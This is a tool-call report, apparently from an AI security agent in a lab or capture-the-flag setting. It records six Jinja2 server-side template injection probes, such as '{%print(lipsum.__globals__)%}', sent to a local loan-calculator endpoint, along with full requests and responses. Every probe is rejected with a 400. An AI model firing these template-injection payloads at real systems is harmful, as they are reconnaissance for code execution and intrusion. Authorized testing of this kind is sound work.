# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrF2D3I9pAZh67qrfH3p8mXd3G
- **Identifier**: ssti_probe_globals

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 6
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%print(lipsum.__globals__)%}'
        - '{%print(cycler)%}'
        - '{%print(url_for)%}'
        - '{%print(get_flashed_messages.__globals__)%}'
        - '{%print(self)%}'
        - '{%print(namespace)%}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 56,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum.__globals__%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum.__globals__%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 332,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1468167790.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_received": true,
      "response_size": 310,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum.__globals__%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28cycler%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28cycler%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 320,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1335843377.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28cycler%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 56,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28url_for%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28url_for%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 321,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1742150571.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_received": true,
      "response_size": 310,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28url_for%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 56,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 346,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1663271316.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 56\r\n\r\nGET parameter `principal` contains forbidden characters.",
      "response_received": true,
      "response_size": 310,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 13,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28self%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28self%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 318,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1287217763.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28self%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 17,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28namespace%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28namespace%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 323,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-706189114.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:33 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28namespace%29%25%7D\u0026term=60"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1699190816.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "400": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum.__globals__%29%25%7D&term=60 -> status=400, body=56 bytes, duration=10ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28cycler%29%25%7D&term=60 -> status=400, body=48 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28url_for%29%25%7D&term=60 -> status=400, body=56 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D&term=60 -> status=400, body=56 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28self%29%25%7D&term=60 -> status=400, body=48 bytes, duration=13ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28namespace%29%25%7D&term=60 -> status=400, body=48 bytes, duration=17ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1699190816.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[400:6]

--- Request #1 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum.__globals__%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum.__globals__%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 56 bytes
Duration: 10ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum.__globals__%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1468167790.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.

--- Request #2 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28cycler%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28cycler%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 6ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28cycler%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1335843377.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

--- Request #3 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28url_for%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28url_for%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 56 bytes
Duration: 5ms
request #3 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28url_for%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1742150571.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.

--- Request #4 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 56 bytes
Duration: 7ms
request #4 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1663271316.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 56

GET parameter `principal` contains forbidden characters.

--- Request #5 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28self%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28self%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 13ms
request #5 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28self%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1287217763.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

--- Request #6 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28namespace%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28namespace%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 17ms
request #6 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28namespace%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-706189114.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:33 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum.__globals__%29%25%7D&term=60 | 400 | 56 | 10ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25print%28cycler%29%25%7D&term=60 | 400 | 48 | 6ms | 
3 | /total_loan_payments?payment=100&principal=%7B%25print%28url_for%29%25%7D&term=60 | 400 | 56 | 5ms | 
4 | /total_loan_payments?payment=100&principal=%7B%25print%28get_flashed_messages.__globals__%29%25%7D&term=60 | 400 | 56 | 7ms | 
5 | /total_loan_payments?payment=100&principal=%7B%25print%28self%29%25%7D&term=60 | 400 | 48 | 13ms | 
6 | /total_loan_payments?payment=100&principal=%7B%25print%28namespace%29%25%7D&term=60 | 400 | 48 | 17ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[400:6]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/18_do_http_request_ssti_probe_globals/manifest.json)
